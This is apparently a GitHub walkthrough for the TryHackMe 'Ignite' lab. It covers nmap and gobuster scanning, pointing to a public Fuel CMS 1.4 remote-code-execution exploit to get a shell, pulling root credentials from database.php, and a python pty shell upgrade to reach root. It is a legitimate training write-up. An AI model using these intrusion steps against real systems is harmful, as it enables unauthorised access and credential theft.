# Solve-CTF-Ignite-THM


<img width="1363" height="651" alt="image" src="https://github.com/user-attachments/assets/a38dd248-ea6c-4fa4-aae6-bea7e18bdfb1" />

---


- **Task 1:Deploy the machine**
- Click "Start Lab Machine" and wait for the machine to start.
- Find the Target IP.
- Connect to the TryHackMe VPN using OpenVPN.
- Check the connection with the target using the ping command.

---

- **Task 2:Reconnaissance**
- Scan the machine using Nmap:
```bash
nmap -sV MACHINE_IP
```
- You will find one open port:
  - Port 80: HTTP
- The web server is running Apache `2.4.18` on Ubuntu.
- Open the target website in your browser and explore it.
- Find hidden directories on the web server using the GoBuster tool.
- Use the command:
```bash
gobuster dir -u http://MACHINE_IP/ -w common.txt
```
- You will discover the `/robots.txt` file.
- Open `http://MACHINE_IP/robots.txt`.
- You will find a directory named `/fuel/`.
- The target website is running Fuel CMS version `1.4`.

---

- **Task 3:Getting a shell**
- Search for known vulnerabilities affecting Fuel CMS version `1.4`.
- You will find an available exploit for Fuel CMS.
- Go to GitHub and search for `https://github.com/ice-wzl/Fuel-1.4.1-RCE-Updated`.
- Download the exploit and follow the instructions provided in the repository.
- Run the exploit against the target machine.
- You will successfully obtain a shell on the target machine.
- Search for the file `user.txt`:
```bash
find / -type f -iname "user.txt" 2>/dev/null
```
- Read the file using:
```bash
cat PATH_YOU_FIND/user.txt
```
- You will find the user flag.

---

- **Task 4:Privilege escalation**
- After getting the user flag, investigate the Fuel CMS configuration files.
- Go to the following directory:
```text
/fuel/application/config/
```
- Open the `database.php` file:
```bash
cat /fuel/application/config/database.php
```
- Look for database credentials inside the configuration file.
- You will discover the following credentials:
```text
Username: root
Password: ******
```
- Do ```su root``` .
- This error should be appear:
```
su: must be run from a terminal
```
- Start an interactive Bash shell using Python:
  - use this :
```bash
python -c "import pty; pty.spawn('/bin/bash')"
```
   - or this :
```
echo "import pty; pty.spawn('/bin/bash')" > /tmp/asdf.py
python /tmp/asdf.py
```
- Switch to the root account:
```bash
su root
```
- Enter the discovered password:
```text
******
```
- Check your current user:
```bash
whoami
```
- The output should be:
```text
root
```
- Search for the root flag:
```bash
find / -type f -iname "root.txt" 2>/dev/null
```
- Read the file:
```bash
cat PATH_YOU_FIND/root.txt
```
- You will find the final flag!

---

[BLack Bart THM](https://tryhackme.com/p/BLackBart)

---

💡 **Note:** 

Progress is not always about how fast you move, but how long you keep moving. Every challenge you complete brings you one step closer to your goal.

**Keep learning, keep practicing, and never give up!**
